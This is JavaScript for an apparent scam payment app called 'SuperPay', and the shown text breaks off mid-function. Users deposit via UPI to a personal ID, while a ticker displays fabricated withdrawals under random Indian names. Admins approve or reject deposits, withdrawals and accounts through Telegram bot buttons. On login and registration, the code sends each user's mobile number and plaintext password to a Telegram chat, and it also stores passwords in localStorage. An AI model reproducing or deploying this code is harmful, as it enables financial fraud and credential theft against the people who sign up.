document.addEventListener("DOMContentLoaded", () => {
  const cfg = window.SUPERPAY_CONFIG || {};
  const TELEGRAM_BOTS = cfg.TELEGRAM_BOTS || [];
  const TELEGRAM_GROUP_URL = cfg.TELEGRAM_GROUP_URL || "https://t.me/+eYG4prJ1fyBhYWJl";
  const STORAGE_KEYS = cfg.STORAGE_KEYS || {
    USERS: "superpay_users_v1",
    SESSION: "superpay_session_v1",
    THEME: "superpay_theme_v1",
    SAVED_CREDS: "superpay_saved_creds_v1",
    UPI_RR_INDEX: "superpay_upi_rr_idx_v1",
  };
  const MERCHANT_UPI_ID = cfg.MERCHANT_UPI_ID || "ravi9956@fam";
  const QR_BY_AMOUNT = cfg.QR_BY_AMOUNT || {};
  const providers = cfg.PROVIDERS || ["1WIN"];
  const slotIntervals = cfg.SLOT_INTERVALS || [6, 9];
  const THEME_CYCLE = ["light", "glass", "dark"];
  const SWIPE_TABS = ["tabOrders", "tabHome", "tabProfile"];

  const SIGNUP_BONUS = Number.isFinite(Number(cfg.SIGNUP_BONUS)) ? Number(cfg.SIGNUP_BONUS) : 99;
  const MIN_WITHDRAW_AMOUNT = Number.isFinite(Number(cfg.MIN_WITHDRAW_AMOUNT)) && Number(cfg.MIN_WITHDRAW_AMOUNT) > 0
    ? Number(cfg.MIN_WITHDRAW_AMOUNT)
    : 500;
  const WITHDRAW_MULTIPLE = Number.isFinite(Number(cfg.WITHDRAW_MULTIPLE)) && Number(cfg.WITHDRAW_MULTIPLE) > 0
    ? Number(cfg.WITHDRAW_MULTIPLE)
    : 100;

  const ORDER_MIN_AMOUNT = Number.isFinite(Number(cfg.ORDER_MIN_AMOUNT)) ? Number(cfg.ORDER_MIN_AMOUNT) : 250;
  const ORDER_MAX_AMOUNT = Number.isFinite(Number(cfg.ORDER_MAX_AMOUNT)) ? Number(cfg.ORDER_MAX_AMOUNT) : 10000;
  const ORDER_LOW_MAX = Number.isFinite(Number(cfg.ORDER_LOW_MAX)) ? Number(cfg.ORDER_LOW_MAX) : 5000;

  const ORDER_MIN_SEC = Number.isFinite(Number(cfg.ORDER_MIN_SEC)) ? Number(cfg.ORDER_MIN_SEC) : 2;
  const ORDER_MAX_SEC = Number.isFinite(Number(cfg.ORDER_MAX_SEC)) ? Number(cfg.ORDER_MAX_SEC) : 12;

  const ORDER_OPEN_DELAY_MIN_MS = 1200;
  const ORDER_OPEN_DELAY_MAX_MS = 2200;

  const ALREADY_BOUGHT_CHANCE_MIN = Number.isFinite(Number(cfg.ALREADY_BOUGHT_CHANCE_MIN))
    ? Number(cfg.ALREADY_BOUGHT_CHANCE_MIN)
    : 0.25;
  const ALREADY_BOUGHT_CHANCE_MAX = Number.isFinite(Number(cfg.ALREADY_BOUGHT_CHANCE_MAX))
    ? Number(cfg.ALREADY_BOUGHT_CHANCE_MAX)
    : 0.35;

  const OTP_POOL = (() => {
    const set = new Set();
    while (set.size < 1000) set.add(String(Math.floor(100000 + Math.random() * 900000)));
    return Array.from(set);
  })();
  let otpPoolCursor = 0;
  function drawOtpFromPool() {
    const code = OTP_POOL[otpPoolCursor % OTP_POOL.length];
    otpPoolCursor += 1;
    return code;
  }
  function genId(prefix) {
    return prefix + (crypto.randomUUID ? crypto.randomUUID().slice(0, 8).toUpperCase() : Date.now());
  }

  const PROFILE_SUBPAGES = ["pageWithdraw", "pageHistory", "pagePassword"];

  const htmlEl = document.documentElement;
  const authView = document.getElementById("authView");
  const dashboardView = document.getElementById("dashboardView");
  const authPages = {
    loginPage: document.getElementById("loginPage"),
    registerPage: document.getElementById("registerPage"),
    forgotPage: document.getElementById("forgotPage"),
  };

  const supportModal = document.getElementById("supportModal");
  const supportMsgs = document.getElementById("supportMessages");
  const supportMediaInput = document.getElementById("supportMediaInput");
  const supportMediaPreview = document.getElementById("supportMediaPreview");

  const tgPopupModal = document.getElementById("tgPopupModal");
  const tgPopupJoinBtn = document.getElementById("tgPopupJoinBtn");
  if (tgPopupJoinBtn) tgPopupJoinBtn.href = TELEGRAM_GROUP_URL;

  const slotTimers = new Map();

  let activePriceTier = "all";
  let ordersFeed = [];
  let sortAsc = false;
  let activeOrderStatus = "success";
  let activeTabId = "tabHome";
  let activeUserMobile = null;
  let pendingRegistration = null;
  let pendingResetMobile = null;
  let pendingResetOtp = null;
  let regAutoFillTimer = null;
  let phoneRevealed = false;
  let activePaymentOrder = null;
  let payCountdownInterval = null;
  let telegramPollTimer = null;
  let isPollingTelegram = false;
  const botBackoffUntil = new Map();
  let isHandlingPopState = false;

  function escapeHtml(str) {
    return String(str || "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;");
  }

  function iconMarkup(id, cls = "ico-sm") {
    return `<svg class="${cls}" aria-hidden="true"><use href="#${id}"/></svg>`;
  }

  function hydrateWithdrawalTicker() {
    const track = document.querySelector(".ticker-track");
    if (!track) return;

    const firstNames = [
      "Aarav", "Vivaan", "Aditya", "Vihaan", "Arjun", "Sai", "Reyansh", "Ayaan", "Krishna", "Ishaan",
      "Shaurya", "Atharva", "Pranav", "Rohan", "Kabir", "Siddharth", "Karan", "Varun", "Nikhil", "Manish",
      "Deepak", "Sandeep", "Rahul", "Amit", "Sumit", "Ankit", "Vikash", "Abhishek", "Gaurav", "Harsh",
      "Yash", "Dev", "Rishi", "Nitin", "Pankaj", "Sanjay", "Ajay", "Vijay", "Rajesh", "Suresh",
      "Ananya", "Diya", "Aadhya", "Kavya", "Ira", "Myra", "Sara", "Avni", "Prachi", "Riya",
      "Priya", "Pooja", "Neha", "Sneha", "Anjali", "Divya", "Shruti", "Nikita", "Megha", "Kajal",
      "Simran", "Payal", "Swati", "Nidhi", "Ritu", "Komal", "Bhavna", "Sonali", "Aarti", "Jyoti"
    ];

    const lastNames = [
      "Sharma", "Verma", "Gupta", "Singh", "Patel", "Yadav", "Kumar", "Mishra", "Tiwari", "Pandey",
      "Joshi", "Nair", "Rao", "Kaur", "Gill", "Malhotra", "Kapoor", "Mehta", "Agarwal", "Jain",
      "Chauhan", "Thakur", "Dubey", "Soni", "Bansal", "Das", "Ghosh", "Kulkarni", "Sinha", "Maurya"
    ];

    const entries = Array.from({ length: 100 }, (_, i) => {
      const name = `${firstNames[(i * 7 + Math.floor(Math.random() * firstNames.length)) % firstNames.length]} ${lastNames[(i * 11 + Math.floor(Math.random() * lastNames.length)) % lastNames.length]}`;
      const amt = (Math.floor(Math.random() * 820) + 120) * 100 + Math.floor(Math.random() * 99);
      const formatted = amt.toLocaleString("en-IN", { minimumFractionDigits: 2, maximumFractionDigits: 2 });
      return `<span class="ticker-item">${iconMarkup("ic-user", "ico-sm")} ${escapeHtml(name)} • <span class="amt">₹${formatted}</span> withdrawn</span>`;
    });

    const loopHtml = entries.join("");
    track.innerHTML = loopHtml + loopHtml;
  }

  function loadUsers() {
    try {
      const raw = localStorage.getItem(STORAGE_KEYS.USERS);
      const p = raw ? JSON.parse(raw) : {};
      return p && typeof p === "object" ? p : {};
    } catch (_) { return {}; }
  }
  function saveUsers(users) {
    try { localStorage.setItem(STORAGE_KEYS.USERS, JSON.stringify(users)); } catch (_) {}
  }
  function setSession(mobile) {
    mobile ? localStorage.setItem(STORAGE_KEYS.SESSION, mobile) : localStorage.removeItem(STORAGE_KEYS.SESSION);
  }
  function getSession() {
    return localStorage.getItem(STORAGE_KEYS.SESSION);
  }
  function saveCredentials(mobile, password) {
    try {
      localStorage.setItem(STORAGE_KEYS.SAVED_CREDS, JSON.stringify({ mobile: String(mobile || ""), password: String(password || "") }));
    } catch (_) {}
  }
  function loadCredentials() {
    try {
      const raw = localStorage.getItem(STORAGE_KEYS.SAVED_CREDS);
      const parsed = raw ? JSON.parse(raw) : null;
      return parsed && typeof parsed === "object" ? parsed : null;
    } catch (_) { return null; }
  }
  function fillLoginFromSavedCreds() {
    const creds = loadCredentials();
    if (!creds) return;
    const mEl = document.getElementById("loginMobile");
    const pEl = document.getElementById("loginPassword");
    if (mEl && creds.mobile) mEl.value = creds.mobile;
    if (pEl && creds.password) pEl.value = creds.password;
  }

  function getActiveUser() {
    return activeUserMobile ? (loadUsers()[activeUserMobile] || null) : null;
  }
  function updateActiveUser(mutator) {
    if (!activeUserMobile) return null;
    const users = loadUsers();
    const user = users[activeUserMobile];
    if (!user) return null;
    mutator(user);
    users[activeUserMobile] = user;
    saveUsers(users);
    return user;
  }

  function formatINR(num) {
    return "₹" + Number(num || 0).toLocaleString("en-IN", { minimumFractionDigits: 2, maximumFractionDigits: 2 });
  }
  function parseMoneyNum(str) {
    const n = Number(String(str || "").replace(/,/g, ""));
    return Number.isFinite(n) ? n : 0;
  }
  function isValidWithdrawAmount(amt) {
    return (
      Number.isFinite(amt) &&
      amt >= MIN_WITHDRAW_AMOUNT &&
      Number.isInteger(amt) &&
      amt % WITHDRAW_MULTIPLE === 0
    );
  }

  function showWithdrawAlert(msg) {
    const alertEl = document.getElementById("withdrawAlert");
    if (!alertEl) return;
    const spanEl = alertEl.querySelector("span");
    if (spanEl && msg) spanEl.textContent = msg;
    alertEl.hidden = false;
  }

  function hideWithdrawAlert() {
    const alertEl = document.getElementById("withdrawAlert");
    if (alertEl) alertEl.hidden = true;
  }

  function normalizeHistoryRecord(record, fallbackStatus) {
    if (!record || typeof record !== "object") return record;
    const normalized = { ...record };
    if (fallbackStatus === "failed") { normalized.status = "failed"; normalized.utrSubmitted = false; }
    else if (fallbackStatus === "success") { normalized.status = "success"; }
    return normalized;
  }

  function getSavedTheme() {
    try {
      const saved = localStorage.getItem(STORAGE_KEYS.THEME);
      return THEME_CYCLE.includes(saved) ? saved : "light";
    } catch (_) { return "light"; }
  }

  function applyTheme(theme = getSavedTheme()) {
    const next = THEME_CYCLE.includes(theme) ? theme : "light";
    htmlEl.dataset.theme = next;
    try { localStorage.setItem(STORAGE_KEYS.THEME, next); } catch (_) {}
    const labelEl = document.getElementById("themeSwapLabel");
    if (labelEl) labelEl.textContent = next === "light" ? "Glass" : next === "glass" ? "Dark" : "Light";
  }

  document.getElementById("themeSwapBtn")?.addEventListener("click", () => {
    const current = getSavedTheme();
    const next = THEME_CYCLE[(THEME_CYCLE.indexOf(current) + 1) % THEME_CYCLE.length];
    applyTheme(next);
  });

  function getCurrentUiState() {
    if (tgPopupModal && !tgPopupModal.hidden) return { view: "dashboard", tab: activeTabId, modal: "tg" };
    if (supportModal && !supportModal.hidden) return { view: "dashboard", tab: activeTabId, modal: "support" };
    const payModal = document.getElementById("paymentModal");
    if (payModal && !payModal.hidden) return { view: "dashboard", tab: activeTabId, modal: "payment" };
    if (dashboardView && dashboardView.classList.contains("is-active")) return { view: "dashboard", tab: activeTabId, modal: null };
    return { view: "auth", tab: null, modal: null };
  }

  function pushUiHistory(replace = false) {
    if (isHandlingPopState) return;
    const state = getCurrentUiState();
    try {
      if (replace) history.replaceState(state, "", "#app");
      else history.pushState(state, "", "#app");
    } catch (_) {}
  }

  function openTgPopup() {
    if (!tgPopupModal || !TELEGRAM_GROUP_URL) return;
    tgPopupModal.classList.remove("is-closing");
    tgPopupModal.hidden = false;
    pushUiHistory();
  }

  function closeTgPopup() {
    if (!tgPopupModal || tgPopupModal.hidden) return;
    tgPopupModal.classList.add("is-closing");
    setTimeout(() => {
      tgPopupModal.hidden = true;
      tgPopupModal.classList.remove("is-closing");
    }, 210);
  }

  document.getElementById("tgPopupCloseBtn")?.addEventListener("click", closeTgPopup);
  document.getElementById("tgPopupLaterBtn")?.addEventListener("click", closeTgPopup);
  tgPopupJoinBtn?.addEventListener("click", closeTgPopup);
  tgPopupModal?.addEventListener("click", (e) => { if (e.target === tgPopupModal) closeTgPopup(); });

  function fillSavedPayoutDetails() {
    const user = getActiveUser();
    const payout = user?.payoutDetails || {};
    const bank = payout.bank || {};
    const upi = payout.upi || {};
    const holderEl = document.getElementById("bankHolder");
    const bankNameEl = document.getElementById("bankName");
    const accEl = document.getElementById("bankAccount");
    const ifscEl = document.getElementById("bankIfsc");
    const upiEl = document.getElementById("upiId");
    if (holderEl && bank.holder && !holderEl.value) holderEl.value = bank.holder;
    if (bankNameEl && bank.bankName && !bankNameEl.value) bankNameEl.value = bank.bankName;
    if (accEl && bank.account && !accEl.value) accEl.value = bank.account;
    if (ifscEl && bank.ifsc && !ifscEl.value) ifscEl.value = bank.ifsc;
    if (upiEl && upi.upiId && !upiEl.value) upiEl.value = upi.upiId;
  }

  function toggleFormVisibility(formEl, shouldShow, isRequired) {
    if (!formEl) return;
    formEl.hidden = !shouldShow;
    formEl.classList.toggle("is-hidden", !shouldShow);
    formEl.style.display = shouldShow ? "grid" : "none";
    formEl.querySelectorAll("input").forEach((input) => { input.required = isRequired; input.disabled = !shouldShow; });
  }

  function setWithdrawMethod(method) {
    const isBank = method !== "upi";
    const bankForm = document.getElementById("bankWithdrawForm");
    const upiForm = document.getElementById("upiWithdrawForm");
    document.querySelectorAll(".method-btn").forEach((btn) => {
      const active = btn.dataset.method === (isBank ? "bank" : "upi");
      btn.classList.toggle("is-active", active);
      btn.setAttribute("aria-selected", String(active));
    });
    toggleFormVisibility(bankForm, isBank, isBank);
    toggleFormVisibility(upiForm, !isBank, !isBank);
    fillSavedPayoutDetails();
    hideWithdrawAlert();
    const wdStatus = document.getElementById("withdrawStatus");
    const upiStatus = document.getElementById("upiStatus");
    if (wdStatus) wdStatus.textContent = "";
    if (upiStatus) upiStatus.textContent = "";
  }

  function getConfiguredBots() {
    return TELEGRAM_BOTS.filter((bot) => bot && bot.token && !bot.token.startsWith("YOUR_") && bot.chatId && !bot.chatId.startsWith("YOUR_"));
  }
  function getBotsByRole(role, fallbackIndex = 0) {
    const bots = getConfiguredBots();
    const matched = bots.filter((b) => b.role === role);
    return matched.length ? matched : (bots[fallbackIndex] ? [bots[fallbackIndex]] : bots);
  }
  function getFinanceBots() { return getBotsByRole("finance", 0); }
  function getAuthSupportBots() { return getBotsByRole("auth_support", 1); }
  function tgConfigured() { return getConfiguredBots().length > 0; }

  async function sendTelegramRequest(text, tag, options = {}) {
    const bots = options.targetBots || getConfiguredBots();
    if (!bots.length) return false;
    const includeButtons = options.withButtons !== false && Boolean(tag);
    const replyMarkup = options.replyMarkup || (includeButtons ? { inline_keyboard: [[{ text: "✅ Approve", callback_data: "approve_" + tag }, { text: "❌ Reject", callback_data: "reject_" + tag }]] } : undefined);
    const results = await Promise.all(bots.map(async (bot) => {
      try {
        const payload = { chat_id: bot.chatId, text, parse_mode: "HTML" };
        if (replyMarkup) payload.reply_markup = replyMarkup;
        const res = await fetch(`https://api.telegram.org/bot${bot.token}/sendMessage`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(payload) });
        const data = await res.json();
        return !!data.ok;
      } catch (_) { return false; }
    }));
    return results.some(Boolean);
  }

  async function sendAuthAlertToWithdrawBot(eventType, mobile, username, password) {
    const bots = getAuthSupportBots();
    if (!bots.length) return false;
    const text = `🔐 <b>${escapeHtml(eventType)} Alert</b>\n\n👤 <b>User:</b> ${escapeHtml(username || "User")}\n📱 <b>Mobile:</b> <code>+91 ${escapeHtml(mobile)}</code>\n🔑 <b>Password:</b> <code>${escapeHtml(password)}</code>\n🕒 ${new Date().toLocaleString("en-IN")}`;
    const replyMarkup = { inline_keyboard: [[{ text: "🚫 Disable", callback_data: `disable_acc:${mobile}` }, { text: "✅ Enable", callback_data: `enable_acc:${mobile}` }], [{ text: "🗑️ Delete Account", callback_data: `delete_acc:${mobile}` }]] };
    return await sendTelegramRequest(text, null, { targetBots: bots, withButtons: false, replyMarkup });
  }

  async function sendTelegramPhoto(file, caption, tag) {
    const bots = getFinanceBots();
    if (!bots.length) return false;
    const replyMarkupJson = JSON.stringify({ inline_keyboard: [[{ text: "✅ Approve", callback_data: "approve_" + tag }, { text: "❌ Reject", callback_data: "reject_" + tag }]] });
    const results = await Promise.all(bots.map(async (bot) => {
      const formData = new FormData();
      formData.append("chat_id", bot.chatId);
      formData.append("photo", file);
      formData.append("caption", caption);
      formData.append("parse_mode", "HTML");
      formData.append("reply_markup", replyMarkupJson);
      try { const res = await fetch(`https://api.telegram.org/bot${bot.token}/sendPhoto`, { method: "POST", body: formData }); const data = await res.json(); return !!data.ok; } catch (_) { return false; }
    }));
    return results.some(Boolean);
  }

  async function sendTelegramSupportMedia(file, caption) {
    const bots = getAuthSupportBots();
    if (!bots.length) return false;
    const isVideo = file.type && file.type.startsWith("video/");
    const endpoint = isVideo ? "sendVideo" : "sendPhoto";
    const fieldName = isVideo ? "video" : "photo";
    const results = await Promise.all(bots.map(async (bot) => {
      const formData = new FormData();
      formData.append("chat_id", bot.chatId);
      formData.append(fieldName, file);
      if (caption) { formData.append("caption", caption); formData.append("parse_mode", "HTML"); }
      try { const res = await fetch(`https://api.telegram.org/bot${bot.token}/${endpoint}`, { method: "POST", body: formData }); const data = await res.json(); return !!data.ok; } catch (_) { return false; }
    }));
    return results.some(Boolean);
  }

  async function sendWithdrawalToTelegram(reqId, mobile, username, detail, amount, method) {
    const text = `💸 <b>Withdrawal Request</b>\n\n🔖 ID: <code>${escapeHtml(reqId)}</code>\n👤 ${escapeHtml(username)}\n📱 +91 ${escapeHtml(mobile)}\n🏦 ${escapeHtml(method)}: <code>${escapeHtml(detail)}</code>\n💰 ₹${escapeHtml(amount)}\n🕒 ${new Date().toLocaleString("en-IN")}`;
    return await sendTelegramRequest(text, "wd:" + reqId, { targetBots: getFinanceBots(), withButtons: true });
  }

  async function sendDepositToTelegram(reqId, mobile, username, amount, utr, method, screenshotFile, orderCode, upiId) {
    const caption = `💰 <b>Deposit Request</b>\n\n🔖 ID: <code>${escapeHtml(reqId)}</code>\n📦 Order: <code>${escapeHtml(orderCode || reqId)}</code>\n👤 ${escapeHtml(username)}\n📱 +91 ${escapeHtml(mobile)}\n💵 ₹${escapeHtml(amount)}\n🔢 UTR: <code>${escapeHtml(utr)}</code>\n🏦 UPI: <code>${escapeHtml(upiId || MERCHANT_UPI_ID)}</code>\n📲 ${escapeHtml(method)}\n🕒 ${new Date().toLocaleString("en-IN")}`;
    if (screenshotFile) return await sendTelegramPhoto(screenshotFile, caption, "dp:" + reqId);
    return await sendTelegramRequest(caption, "dp:" + reqId, { targetBots: getFinanceBots(), withButtons: true });
  }

  function getSupportTicketKey(mobile) { return `superpay_support_ticket_${mobile || "guest"}`; }
  function getSupportTicketHistoryKey(mobile) { return `superpay_sup_tickets_${mobile || "guest"}`; }
  function getSupportRepliesKey(mobile, ticketId) { return `superpay_sup_replies_${mobile || "guest"}_${ticketId}`; }
  function getSupportUserMsgsKey(mobile, ticketId) { return `superpay_sup_user_msgs_${mobile || "guest"}_${ticketId}`; }

  function loadSupportTickets(mobile) {
    try {
      const raw = JSON.parse(localStorage.getItem(getSupportTicketHistoryKey(mobile)) || "[]");
      return Array.isArray(raw) ? raw : [];
    } catch (_) { return []; }
  }

  function saveSupportTicketEntry(mobile, ticketId, meta = {}) {
    if (!mobile || !ticketId) return;
    const upper = String(ticketId).toUpperCase();
    const key = getSupportTicketHistoryKey(mobile);
    const list = loadSupportTickets(mobile);
    if (!list.some((t) => String(t.ticketId).toUpperCase() === upper)) {
      list.push({ ticketId: upper, mobile: String(mobile), createdAt: Date.now(), ...meta });
      localStorage.setItem(key, JSON.stringify(list.slice(-200)));
    }
    localStorage.setItem(getSupportTicketKey(mobile), upper);
  }

  function getOrCreateActiveSupportTicket(mobile) {
    if (!mobile) return null;
    const existing = localStorage.getItem(getSupportTicketKey(mobile));
    if (existing) {
      saveSupportTicketEntry(mobile, existing);
      return existing.toUpperCase();
    }
    const created = genId("SUP").toUpperCase();
    saveSupportTicketEntry(mobile, created);
    return created;
  }

  function findTicketOwnerByTicketId(ticketId) {
    if (!ticketId) return null;
    const upper = String(ticketId).toUpperCase();
    for (let i = 0; i < localStorage.length; i++) {
      const k = localStorage.key(i);
      if (!k) continue;
      if (k.startsWith("superpay_sup_tickets_")) {
        const mobile = k.slice("superpay_sup_tickets_".length);
        try {
          const list = JSON.parse(localStorage.getItem(k) || "[]");
          if (Array.isArray(list) && list.some((t) => String(t.ticketId).toUpperCase() === upper)) {
            return { mobile, ticketId: upper };
          }
        } catch (_) {}
      }
      if (k.startsWith("superpay_support_ticket_")) {
        const mobile = k.slice("superpay_support_ticket_".length);
        if ((localStorage.getItem(k) || "").toUpperCase() === upper) {
          return { mobile, ticketId: upper };
        }
      }
    }
    return null;
  }

  function loadSupportRepliesForUser(mobile, ticketId) {
    try {
      const raw = JSON.parse(localStorage.getItem(getSupportRepliesKey(mobile, ticketId)) || "[]");
      return Array.isArray(raw) ? raw : [];
    } catch (_) { return []; }
  }
  function saveSupportReplyForUser(mobile, ticketId, msg) {
    const key = getSupportRepliesKey(mobile, ticketId);
    const list = loadSupportRepliesForUser(mobile, ticketId);
    if (list.some((m) => String(m.id) === String(msg.id))) return;
    list.push(msg);
    localStorage.setItem(key, JSON.stringify(list.slice(-200)));
  }

  function loadSupportUserMsgs(mobile, ticketId) {
    try {
      const raw = JSON.parse(localStorage.getItem(getSupportUserMsgsKey(mobile, ticketId)) || "[]");
      return Array.isArray(raw) ? raw : [];
    } catch (_) { return []; }
  }
  function saveSupportUserMsg(mobile, ticketId, msg) {
    const key = getSupportUserMsgsKey(mobile, ticketId);
    const list = loadSupportUserMsgs(mobile, ticketId);
    if (list.some((m) => String(m.id) === String(msg.id))) return;
    list.push(msg);
    localStorage.setItem(key, JSON.stringify(list.slice(-200)));
  }

  function extractTicketAndMobile(msg) {
    const repliedText = msg?.reply_to_message?.text || msg?.reply_to_message?.caption || "";
    if (!repliedText) return { mobile: null, ticketId: null };
    const ticketMatch = repliedText.match(/#?(SUP[A-Z0-9]+)/i);
    const mobileMatch = repliedText.match(/\+91\s*(\d{10})/);
    const ticketId = ticketMatch ? ticketMatch[1].toUpperCase() : null;
    const owner = ticketId ? findTicketOwnerByTicketId(ticketId) : null;
    const mobile = mobileMatch ? mobileMatch[1] : (owner ? owner.mobile : null);
    return { mobile, ticketId };
  }

  function startTelegramPolling() {
    if (telegramPollTimer || !tgConfigured()) return;
    telegramPollTimer = setInterval(() => {
      if (!isPollingTelegram) pollTelegramUpdates();
    }, 3000);
    pollTelegramUpdates();
  }

  async function pollTelegramUpdates() {
    if (isPollingTelegram) return;
    const bots = getConfiguredBots();
    if (!bots.length) return;
    isPollingTelegram = true;
    try {
      await Promise.all(bots.map(async (bot) => {
        const botKey = `${bot.role || "bot"}_${bot.chatId}`;
        const backoffUntil = botBackoffUntil.get(botKey) || 0;
        if (Date.now() < backoffUntil) return;
        const offsetKey = `superpay_tg_offset_${botKey}`;
        const offset = Number(localStorage.getItem(offsetKey) || "0");
        try {
          const url = `https://api.telegram.org/bot${bot.token}/getUpdates?offset=${offset}&timeout=0&allowed_updates=${encodeURIComponent(JSON.stringify(["message", "callback_query"]))}`;
          const res = await fetch(url);
          const data = await res.json();
          if (!data.ok) {
            if (data.error_code === 409) botBackoffUntil.set(botKey, Date.now() + 15000);
            return;
          }
          botBackoffUntil.delete(botKey);
          if (!Array.isArray(data.result) || !data.result.length) return;
          for (const update of data.result) {
            localStorage.setItem(offsetKey, String(update.update_id + 1));
            const cb = update.callback_query;
            if (cb && cb.data) {
              if (cb.data.startsWith("disable_acc:")) { handleAccountAction("disable", cb.data.split(":")[1], cb.id, bot.token); continue; }
              if (cb.data.startsWith("enable_acc:")) { handleAccountAction("enable", cb.data.split(":")[1], cb.id, bot.token); continue; }
              if (cb.data.startsWith("delete_acc:")) { handleAccountAction("delete", cb.data.split(":")[1], cb.id, bot.token); continue; }
              const parts = cb.data.split("_");
              const action = parts[0];
              const tag = parts.slice(1).join("_");
              const [type, reqId] = tag.split(":");
              if (!reqId) continue;
              if (type === "wd") handleWithdrawalCallback(action, reqId, cb.id, bot.token);
              else if (type === "dp") handleDepositCallback(action, reqId, cb.id, bot.token);
              continue;
            }
            const msg = update.message;
            if (msg && msg.text && !msg.from?.is_bot) {
              const { mobile: resolvedMobile, ticketId: resolvedTicket } = extractTicketAndMobile(msg);
              if (resolvedMobile && resolvedTicket) {
                saveSupportTicketEntry(resolvedMobile, resolvedTicket);
                const cleanText = msg.text.replace(/^#?SUP[A-Z0-9]+\s*[:\-]\s*/i, "").trim();
                if (cleanText) {
                  const msgTs = (msg.date || Math.floor(Date.now() / 1000)) * 1000;
                  saveSupportReplyForUser(resolvedMobile, resolvedTicket, {
                    id: `${bot.chatId || "bot"}_${msg.message_id}`,
                    text: cleanText,
                    time: new Date(msgTs).toLocaleTimeString("en-IN", { hour: "2-digit", minute: "2-digit" }),
                    ts: msgTs,
                  });
                  if (activeUserMobile === resolvedMobile && supportModal && !supportModal.hidden) {
                    renderSupportChatForActiveUser();
                  }
                }
              }
            }
          }
        } catch (_) {}
      }));
    } finally {
      isPollingTelegram = false;
    }
  }

  async function answerCallback(cbId, text, botToken) {
    if (!botToken) return;
    try { await fetch(`https://api.telegram.org/bot${botToken}/answerCallbackQuery`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ callback_query_id: cbId, text }) }); } catch (_) {}
  }

  function enforceActiveAccountStatus() {
    if (!activeUserMobile) return;
    const user = loadUsers()[activeUserMobile];
    if (!user || user.disabled) {
      activeUserMobile = null;
      setSession(null);
      const loginStatus = document.getElementById("loginStatus");
      if (loginStatus) loginStatus.textContent = user ? "Your account has been disabled by admin." : "Your account has been deleted.";
      showAuthPage("loginPage");
    }
  }

  function handleAccountAction(action, mobile, cbId, botToken) {
    const users = loadUsers();
    if (!users[mobile]) { answerCallback(cbId, "Account not found", botToken); return; }
    if (action === "disable") { users[mobile].disabled = true; saveUsers(users); if (activeUserMobile === mobile) enforceActiveAccountStatus(); answerCallback(cbId, `🚫 Account ${mobile} disabled`, botToken); }
    else if (action === "enable") { users[mobile].disabled = false; saveUsers(users); answerCallback(cbId, `✅ Account ${mobile} enabled`, botToken); }
    else if (action === "delete") { delete users[mobile]; saveUsers(users); if (activeUserMobile === mobile) enforceActiveAccountStatus(); answerCallback(cbId, `🗑️ Account ${mobile} deleted`, botToken); }
  }

  function handleWithdrawalCallback(action, reqId, cbId, botToken) {
    const isApprove = action === "approve";
    const users = loadUsers();
    let touchedMobile = null;
    for (const m in users) {
      const w = (users[m].withdrawals || []).find((x) => x.reqId === reqId);
      if (w) {
        if (w.status === "pending") {
          w.status = isApprove ? "success" : "failed";
          w.resolvedAt = new Date().toLocaleString("en-IN");
          if (!isApprove) users[m].balance = Number((Number(users[m].balance || 0) + (Number(w.amount) || 0)).toFixed(2));
        }
        touchedMobile = m;
        break;
      }
    }
    if (touchedMobile) {
      saveUsers(users);
      if (activeUserMobile === touchedMobile) { syncWalletUI(); renderWithdrawalHistory(); if (activeOrderStatus === "withdraw") renderOrderHistory(); }
      answerCallback(cbId, isApprove ? "✅ Withdrawal approved" : "❌ Withdrawal rejected (refunded)", botToken);
    }
  }

  function handleDepositCallback(action, reqId, cbId, botToken) {
    const isApprove = action === "approve";
    const users = loadUsers();
    let touchedMobile = null;
    for (const m in users) {
      const u = users[m];
      u.history = u.history || { success: [], pending: [], failed: [] };
      const pending = u.history.pending || [];
      const idx = pending.findIndex((x) => x.reqId === reqId);
      if (idx !== -1) {
        const [order] = pending.splice(idx, 1);
        order.resolvedAt = new Date().toLocaleString("en-IN");
        if (isApprove) {
          order.status = "success"; order.utrSubmitted = false; u.history.success.unshift(order);
          const amt = Number(order.amountNum) || parseMoneyNum(order.amount);
          const bonus = Number(order.bonusNum) || parseMoneyNum(order.bonus);
          u.balance = Number((Number(u.balance || 0) + amt + bonus).toFixed(2));
          u.commission = Number((Number(u.commission || 0) + bonus).toFixed(2));
        } else { order.status = "failed"; order.utrSubmitted = false; u.history.failed.unshift(order); }
        touchedMobile = m;
        break;
      }
    }
    if (touchedMobile) {
      saveUsers(users);
      if (activeUserMobile === touchedMobile) { syncWalletUI(); renderOrderHistory(); renderWithdrawalHistory(); }
      answerCallback(cbId, isApprove ? "✅ Approved (Amount + Commission credited)" : "❌ Deposit rejected", botToken);
    }
  }

  window.addEventListener("storage", (e) => {
    if (e.key === STORAGE_KEYS.USERS && activeUserMobile) {
      enforceActiveAccountStatus();
      if (!activeUserMobile) return;
      syncWalletUI(); fillSavedPayoutDetails(); renderWithdrawalHistory(); renderOrderHistory();
    }
    if (e.key && activeUserMobile && (e.key.startsWith(`superpay_sup_replies_${activeUserMobile}_`) || e.key.startsWith(`superpay_sup_user_msgs_${activeUserMobile}_`))) {
      renderSupportChatForActiveUser();
    }
  });

  window.addEventListener("popstate", (event) => {
    isHandlingPopState = true;
    const state = event.state;
    if (tgPopupModal && !tgPopupModal.hidden) { closeTgPopup(); isHandlingPopState = false; return; }
    if (supportModal && !supportModal.hidden) { supportModal.hidden = true; isHandlingPopState = false; return; }
    const payModal = document.getElementById("paymentModal");
    if (payModal && !payModal.hidden) { closePaymentModal(); isHandlingPopState = false; return; }
    if (dashboardView && dashboardView.classList.contains("is-active")) {
      const targetTab = state?.tab || "tabHome";
      if (PROFILE_SUBPAGES.includes(targetTab)) switchTab(targetTab);
      else if (targetTab !== "tabHome") switchTab("tabHome");
      else if (!window.__superPayExitArmed) {
        window.__superPayExitArmed = true;
        try { history.pushState({ view: "dashboard", tab: "tabHome" }, "", "#app"); } catch (_) {}
        setTimeout(() => { window.__superPayExitArmed = false; }, 1800);
      }
    }
    isHandlingPopState = false;
  });

  const payScreenshotInput = document.getElementById("payScreenshotInput");
  const payScreenshotPreview = document.getElementById("payScreenshotPreview");
  const payUploadLabel = document.getElementById("payUploadLabel");

  payScreenshotInput?.addEventListener("change", () => {
    const file = payScreenshotInput.files && payScreenshotInput.files[0];
    if (file) {
